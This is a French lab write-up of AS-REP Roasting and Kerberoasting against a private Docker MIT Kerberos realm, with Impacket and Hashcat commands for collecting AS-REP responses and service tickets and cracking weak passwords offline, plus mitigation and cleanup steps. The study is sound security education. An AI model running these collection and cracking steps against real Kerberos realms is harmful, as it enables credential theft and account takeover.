# Étude expérimentale de la sécurité de MIT Kerberos

## AS-REP Roasting et Kerberoasting — laboratoire `LAB.TEST`

Ce document présente deux expériences de sécurité sur une infrastructure MIT Kerberos V5 déployée avec Docker Compose. Les principaux concernés sont créés spécialement dans le royaume privé `LAB.TEST` et utilisent des secrets faibles définis pour la démonstration. Les données collectées ne doivent pas être réutilisées sur des systèmes extérieurs au laboratoire.

Le protocole Kerberos et le chiffrement AES ne sont pas cassés par ces expériences. Les attaques consistent à récupérer des données chiffrées, puis à **tester hors ligne des mots de passe candidats** pour retrouver une clé de longue durée insuffisamment robuste.

L'outil de collecte est **Impacket 0.13.1**, exécuté dans l'image Docker d'audit. **Hashcat 8.1.0** est utilisé sur l'hôte pour les deux expériences. Le paquet Hashcat de certaines versions de Debian, notamment `v6.2.6`, ne propose pas le mode AS-REP AES256 `32200` ; une version récente est donc installée séparément.

## 1. Architecture du laboratoire

L'environnement étudié comprend un KDC MIT Kerberos (`kdc.lab.test`), un client Kerberos et une application (`app.lab.test`), reliés au réseau Docker `mit-kerberos-lab_labnet`. Le royaume Kerberos est `LAB.TEST`.

| Expérience | Principal cible | Condition étudiée | Récupération | Essais hors ligne |
|---|---|---|---|---|
| AS-REP Roasting | `asrep-demo@LAB.TEST` | Préauthentification désactivée et mot de passe faible | Impacket `GetNPUsers.py` | Hashcat, mode `32200` (AES256) |
| Kerberoasting | `roast/weak.lab.test@LAB.TEST` | Clé de service dérivée d'un mot de passe faible | `kvno` et `get_tgs_hash.py` | Hashcat, mode `19700` (AES256) |

Les fichiers nécessaires sont organisés comme suit :

```text
Docker_comparison_deployment/kerberos-lab/
├── compose.yaml
├── app/
├── ca/
├── config/
├── kdc/
├── audit/
│   ├── Dockerfile
│   ├── fix_asrep_aes.py
│   ├── get_tgs_hash.py
│   ├── mots-lab.txt
│   ├── README-TP.md
│   └── out/
└── pki/                  # Certificats générés localement, non versionnés
```

`audit/Dockerfile` construit l'environnement Impacket. `audit/get_tgs_hash.py` extrait la partie chiffrée d'un ticket de service depuis le cache MIT Kerberos. Le fichier `audit/mots-lab.txt` est un dictionnaire contenant uniquement des mots de passe de laboratoire. `audit/out/` est réservé aux résultats temporaires, aux tickets et aux fichiers de récupération.

Le script historique `fix_asrep_aes.py` n'est **pas utilisé dans le parcours Hashcat** décrit ici : Hashcat 8.1.0 accepte directement le format AS-REP AES256 exporté par Impacket 0.13.1. Aucun fichier `convert_asrep.py` n'est requis.

## 2. Préparation de l'environnement

Les commandes sont exécutées sur Debian, depuis la racine de `kerberos-lab`. L'infrastructure KDC, les certificats nécessaires aux montages Docker et les principaux applicatifs sont installés conformément au guide de déploiement MIT Kerberos du dépôt. La génération des certificats doit précéder le premier `docker compose up` : les fichiers `pki/` sont volontairement absents du dépôt Git.

```bash
cd ~/Implementation-kerberos/Docker_comparison_deployment/kerberos-lab
sudo docker compose up -d kdc client
sudo docker compose ps
mkdir -p audit/out
chmod 700 audit/out
```

La commande `up -d` démarre les services en arrière-plan ; `ps` permet de contrôler leur état. Le KDC doit être opérationnel avant de créer des principaux ou de récupérer des tickets.

### 2.1 Installation de Hashcat 8.1.0 sur Debian

Les dépendances de compilation et le moteur OpenCL CPU sont installés avec APT :

```bash
sudo apt update
sudo apt install -y git build-essential make pkg-config \
  pocl-opencl-icd ocl-icd-libopencl1 clinfo
```

La version disponible dans les dépôts Debian peut être différente de celle requise pour le mode `32200`. La version 8.1.0 est donc compilée dans un dossier indépendant, **sans remplacer** `/usr/bin/hashcat` :

```bash
mkdir -p ~/outils-kerberos
cd ~/outils-kerberos

git clone --depth 1 --branch v8.1.0 \
  https://github.com/hashcat/hashcat.git hashcat-v8.1.0
cd hashcat-v8.1.0

git submodule update --init --recursive
make -j"$(nproc)"
```

L'exécutable est ensuite appelé par son chemin absolu. Le fait de se placer dans son répertoire ne suffit pas : la commande `hashcat` seule peut continuer à invoquer l'ancienne version installée dans `/usr/bin`.

```bash
~/outils-kerberos/hashcat-v8.1.0/hashcat --version
~/outils-kerberos/hashcat-v8.1.0/hashcat -I
```

Le résultat attendu pour la première commande est `v8.1.0`. L'option `-I` affiche les périphériques OpenCL disponibles. Sur une machine sans GPU accessible, le pilote **PoCL** permet l'exécution sur processeur, si son périphérique est reconnu.

Pour les commandes suivantes, le binaire est défini une fois dans le terminal :

```bash
HASHCAT="$HOME/outils-kerberos/hashcat-v8.1.0/hashcat"
```

### 2.2 Construction de l'image Impacket

```bash
cd ~/Implementation-kerberos/Docker_comparison_deployment/kerberos-lab
sudo docker build -t kerberos-audit:lab ./audit
sudo docker run --rm --network none kerberos-audit:lab GetNPUsers.py -h
```

La construction installe Impacket dans un conteneur séparé. L'accès au réseau du laboratoire est réservé aux commandes qui interrogent le KDC ; l'extraction d'un ticket déjà présent dans un fichier `ccache` peut se faire sans accès réseau.

### 2.3 Dictionnaire de laboratoire

```bash
printf 'password\nazerty\nbonjour\nKerberos2026!\nRoast2026!\n' > audit/mots-lab.txt
```

Ce fichier représente un ensemble volontairement restreint de candidats. Pour que les expériences soient reproductibles, les deux principaux de démonstration doivent utiliser les mots de passe correspondants. Aucun secret réel ne doit être inclus dans ce dictionnaire.

## 3. AS-REP Roasting

### 3.1 Principe

Un principal Kerberos dont la préauthentification n'est pas obligatoire peut recevoir une réponse AS-REP sans avoir préalablement prouvé la connaissance de son secret. Une partie de cette réponse étant chiffrée sous la clé de longue durée du compte, elle peut servir de support à des essais de mots de passe hors ligne.

L'expérience utilise le principal `asrep-demo@LAB.TEST` et le chiffrement AES256 (etype `18`).

### 3.2 Création et configuration du principal

```bash
sudo docker compose exec kdc kadmin.local -q 'addprinc asrep-demo'
```

Lors de la création, définir le mot de passe de démonstration `Kerberos2026!`. Si le principal existe déjà, lui affecter explicitement le même secret pour obtenir une expérience reproductible :

```bash
sudo docker compose exec kdc kadmin.local -q \
  'cpw -pw Kerberos2026! asrep-demo'
```

La préauthentification est ensuite désactivée pour ce compte de test uniquement :

```bash
sudo docker compose exec kdc kadmin.local -q \
  'modprinc -requires_preauth asrep-demo'
sudo docker compose exec kdc kadmin.local -q 'getprinc asrep-demo'
```

`getprinc` permet de constater les types de chiffrement disponibles et l'absence de l'attribut `REQUIRES_PRE_AUTH`. L'usage d'un mot de passe faible et la désactivation de la préauthentification sont limités à ce principal temporaire.

### 3.3 Collecte AS-REP avec Impacket

```bash
printf 'asrep-demo\n' > audit/out/users.txt

sudo docker run --rm \
  --network mit-kerberos-lab_labnet \
  -v "$PWD/audit/out:/work" \
  kerberos-audit:lab \
  GetNPUsers.py LAB.TEST/ \
    -no-pass \
    -usersfile /work/users.txt \
    -dc-ip kdc.lab.test \
    -format hashcat \
    -outputfile /work/asrep.raw
```

`-no-pass` évite de fournir le mot de passe du principal interrogé ; `-usersfile` restreint la collecte au compte de test ; `-dc-ip` désigne le KDC. Le volume Docker `-v` enregistre le résultat dans `audit/out/asrep.raw` sur l'hôte.

Avec Impacket 0.13.1, une réponse AES256 suit la structure :

```text
$krb5asrep$18$asrep-demo$LAB.TEST$CHECKSUM$DONNEES_CHIFFREES
```

Le champ `CHECKSUM` est représenté par 24 caractères hexadécimaux, soit 12 octets. Le fichier **`asrep.raw` est utilisé directement par Hashcat** : aucune conversion pour John n'est nécessaire.

Pour afficher uniquement le début de la ligne :

```bash
cut -c 1-75 audit/out/asrep.raw
```

### 3.4 Test de dictionnaire avec Hashcat

Depuis le même terminal, après la définition de `HASHCAT` :

```bash
"$HASHCAT" -m 32200 -a 0 \
  audit/out/asrep.raw \
  audit/mots-lab.txt \
  --potfile-path "$PWD/audit/out/hashcat-asrep.pot"
```

| Option | Signification |
|---|---|
| `-m 32200` | Kerberos AS-REP, AES256, etype `18` |
| `-a 0` | Test de dictionnaire sans règles additionnelles |
| `audit/out/asrep.raw` | Export Impacket d'origine |
| `audit/mots-lab.txt` | Mots de passe candidats du laboratoire |
| `--potfile-path` | Emplacement local du résultat retrouvé |

Le processeur peut être utilisé via PoCL lorsque le périphérique OpenCL CPU est disponible. L'option `-D 1` permet de restreindre l'exécution aux périphériques CPU lorsque cela est nécessaire.

Afficher le résultat enregistré :

```bash
"$HASHCAT" -m 32200 --show \
  audit/out/asrep.raw \
  --potfile-path "$PWD/audit/out/hashcat-asrep.pot"
```

### 3.5 Résultat expérimental observé

L'expérience a été validée avec **Hashcat v8.1.0**, **Impacket v0.13.1** et un backend **OpenCL PoCL sur CPU**. Une réponse AS-REP AES256 a été récupérée pour `asrep-demo@LAB.TEST`, puis soumise à un dictionnaire de neuf candidats.

Extrait du résultat Hashcat :

```text
Hash.Mode........: 32200 (Kerberos 5, etype 18, AS-REP)
Status...........: Cracked
Recovered........: 1/1 (100.00%) Digests, 1 (100.00%) new
Progress.........: 9/9 (100.00%)
```

Le mot de passe de démonstration **`Kerberos2026!`** a été retrouvé. Ce résultat confirme qu'une réponse AS-REP récupérée sans préauthentification peut permettre de vérifier hors ligne un mot de passe faible. Il ne démontre aucune faiblesse intrinsèque du chiffrement AES256.

### 3.6 Réduction du risque

À l'issue de l'expérience, la préauthentification est réactivée et la clé faible est remplacée :

```bash
sudo docker compose exec kdc kadmin.local -q \
  'modprinc +requires_preauth asrep-demo'
sudo docker compose exec kdc kadmin.local -q \
  'cpw -randkey asrep-demo'
```

Une fois la préauthentification exigée, une simple demande sans secret ne doit plus produire une AS-REP exploitable selon ce scénario. La rotation vers une clé aléatoire supprime également le mot de passe de démonstration.

## 4. Kerberoasting

### 4.1 Principe

Un client Kerberos authentifié peut demander un ticket de service au TGS. Le ticket est chiffré en partie sous la clé de longue durée du service ; si cette clé dépend d'un mot de passe faible, ses données chiffrées peuvent permettre des essais de dictionnaire hors ligne.

L'expérience cible uniquement le principal dédié `roast/weak.lab.test@LAB.TEST`. Le principal de l'application `HTTP/app.lab.test@LAB.TEST` et sa keytab ne sont pas modifiés.

### 4.2 Création du principal de service

```bash
sudo docker compose exec kdc kadmin.local -q \
  'addprinc roast/weak.lab.test'
```

Définir `Roast2026!` comme mot de passe de démonstration. Pour un principal de test déjà présent, ce mot de passe peut être réappliqué explicitement :

```bash
sudo docker compose exec kdc kadmin.local -q \
  'cpw -pw Roast2026! roast/weak.lab.test'
```

### 4.3 Obtention du ticket de service

```bash
sudo docker compose exec client kdestroy || true
sudo docker compose exec client kinit alice@LAB.TEST
sudo docker compose exec client kvno roast/weak.lab.test@LAB.TEST
sudo docker compose exec client klist -e
```

`kinit` authentifie Alice et obtient un TGT. `kvno` provoque une demande de ticket pour le service de démonstration. `klist -e` permet de vérifier le principal du service et le type de chiffrement du ticket obtenu.

Le cache de tickets est copié sur l'hôte :

```bash
sudo docker compose cp \
  client:/tmp/krb5cc_client \
  ./audit/out/roast.ccache
```

Ce fichier contient des informations d'authentification temporaires et doit rester privé.

### 4.4 Extraction du ticket avec Impacket

```bash
sudo docker run --rm --network none \
  -v "$PWD/audit/out:/work" \
  kerberos-audit:lab \
  python /opt/audit/get_tgs_hash.py \
    /work/roast.ccache \
    roast/weak.lab.test@LAB.TEST \
    /work/roast.hash
```

Le script extrait la partie chiffrée du ticket de service présent dans le cache et écrit un format exploitable par Hashcat. Il ne réalise pas lui-même les essais de mots de passe. Le type AES du ticket détermine le mode :

| Etype | Algorithme | Mode Hashcat |
|---|---|---|
| `17` | AES128 | `19600` |
| `18` | AES256 | `19700` |

Le script utilise le sel MIT Kerberos habituel associé au nom du service. Si les clés ont été créées avec un sel personnalisé, le résultat extrait doit être adapté en conséquence.

### 4.5 Test de dictionnaire avec Hashcat

Pour un ticket **AES256 (etype 18)** :

```bash
"$HASHCAT" -m 19700 -a 0 \
  audit/out/roast.hash \
  audit/mots-lab.txt \
  --potfile-path "$PWD/audit/out/hashcat-tgs.pot"

"$HASHCAT" -m 19700 --show \
  audit/out/roast.hash \
  --potfile-path "$PWD/audit/out/hashcat-tgs.pot"
```

Si le ticket utilise AES128 (etype `17`), substituer le mode `19600` au mode `19700`.

**État de validation :** le mode et les étapes de collecte sont documentés pour le laboratoire, mais aucun résultat de cassage Kerberoasting n'est établi par les traces expérimentales présentées ici. Le résultat doit être consigné après exécution, sans présumer de son succès.

### 4.6 Réduction du risque

Le secret faible du service de démonstration peut être remplacé par une clé aléatoire :

```bash
sudo docker compose exec kdc kadmin.local -q \
  'cpw -randkey roast/weak.lab.test'
```

Pour un service réellement déployé, la rotation de sa clé impose aussi de mettre à jour sa keytab, sans quoi ses tickets ne pourront plus être vérifiés avec l'ancienne clé.

## 5. Analyse comparative

| Propriété | AS-REP Roasting | Kerberoasting |
|---|---|---|
| Principal ciblé | Utilisateur sans préauthentification obligatoire | Service Kerberos |
| Données obtenues | Réponse AS-REP | Ticket de service |
| Session Kerberos préalable pour la collecte | Non | Oui dans le scénario étudié |
| Faiblesse exploitée | Préauthentification désactivée et secret faible | Secret de service faible |
| Mode Hashcat AES256 | `32200` | `19700` |
| Mesure essentielle | Exiger la préauthentification | Utiliser des clés de service aléatoires |

Les deux expériences illustrent l'importance des secrets de longue durée et de la configuration des principaux. La disponibilité de données chiffrées n'implique pas que leur cassage soit possible dans un délai réaliste : ce sont notamment les mots de passe prévisibles qui rendent le test de dictionnaire efficace.

L'expérience AS-REP a produit un résultat confirmé : un mot de passe de laboratoire a été retrouvé parmi neuf candidats. Le Kerberoasting suit un chemin technique distinct, basé sur un ticket de service et un mode Hashcat propre aux tickets TGS AES.

## 6. Incidents techniques et interprétation

**Le binaire `hashcat` affiche `v6.2.6`.** Il s'agit du paquet Debian présent dans le `PATH`, qui peut ne pas disposer du mode `32200`. L'exécutable compilé dans `~/outils-kerberos/hashcat-v8.1.0/hashcat` doit être appelé explicitement. Se placer dans le dossier des sources ne modifie pas la résolution de la commande `hashcat`.

**La sortie AS-REP est récupérée, mais John ne retrouve pas le secret.** Le convertisseur historique `fix_asrep_aes.py` n'est pas nécessaire pour le parcours principal. Le format Impacket 0.13.1 sépare le checksum et les données chiffrées ; un script qui concatène les deux champs puis prélève les douze derniers octets ne produit pas nécessairement un format John correct. Pour éviter cette étape, le fichier `asrep.raw` est fourni directement à Hashcat `-m 32200`.

**Hashcat indique `Token length exception` ou `No hashes loaded`.** Le fichier AS-REP doit correspondre au format attendu pour le mode sélectionné. Pour AS-REP AES256, vérifier le préfixe `$krb5asrep$18$` et utiliser le fichier Impacket d'origine ; ne pas lui substituer le fichier destiné à John.

**Hashcat affiche `No devices found`.** Vérifier la présence d'un périphérique OpenCL avec `"$HASHCAT" -I`, l'installation de `pocl-opencl-icd` et la disponibilité du processeur ou du GPU dans l'environnement Debian/WSL.

**Hashcat termine avec `Exhausted`.** Tous les candidats ont été essayés sans résultat. Un mot de passe différent, un fichier collecté avant la dernière rotation de clé ou un format incorrect peuvent expliquer l'échec. Après changement d'un secret de démonstration, une nouvelle réponse AS-REP ou un nouveau ticket doivent être collectés.

**Le script d'extraction de ticket est absent de l'image Docker.** Reconstruire l'image d'audit après toute modification de `audit/get_tgs_hash.py` :

```bash
sudo docker build -t kerberos-audit:lab ./audit
```

**Le KDC échoue sur un montage de certificat PKINIT.** Les fichiers `pki/` ne sont pas versionnés et doivent être générés avant le démarrage des services. Un chemin de certificat absent peut être créé comme dossier par Docker Compose, empêchant le montage du fichier attendu. La procédure de génération PKI figure dans le guide de déploiement MIT Kerberos.

## 7. Nettoyage

Les principaux de test peuvent être supprimés après les expériences :

```bash
sudo docker compose exec kdc kadmin.local -q \
  'delprinc -force asrep-demo'
sudo docker compose exec kdc kadmin.local -q \
  'delprinc -force roast/weak.lab.test'
sudo docker compose exec client kdestroy || true
```

Les fichiers temporaires sont ensuite supprimés :

```bash
sudo rm -f \
  audit/out/asrep.raw \
  audit/out/asrep.john \
  audit/out/users.txt \
  audit/out/roast.ccache \
  audit/out/roast.hash \
  audit/out/hashcat-asrep.pot \
  audit/out/hashcat-tgs.pot \
  audit/out/john-lab.pot
```

`sudo docker compose down` arrête les services sans supprimer le volume persistant du KDC. L'option `-v` ne doit pas être utilisée si cette base doit être conservée. Les fichiers `pki/`, `secrets/` et `audit/out/` restent exclus du versionnement Git.

## Références

- [MIT Kerberos — documentation officielle](https://web.mit.edu/kerberos/krb5-latest/doc/)
- [Impacket — Fortra](https://github.com/fortra/impacket)
- [Hashcat — site officiel et téléchargement](https://hashcat.net/hashcat/)
- [Hashcat — instructions de compilation](https://github.com/hashcat/hashcat/blob/master/BUILD.md)
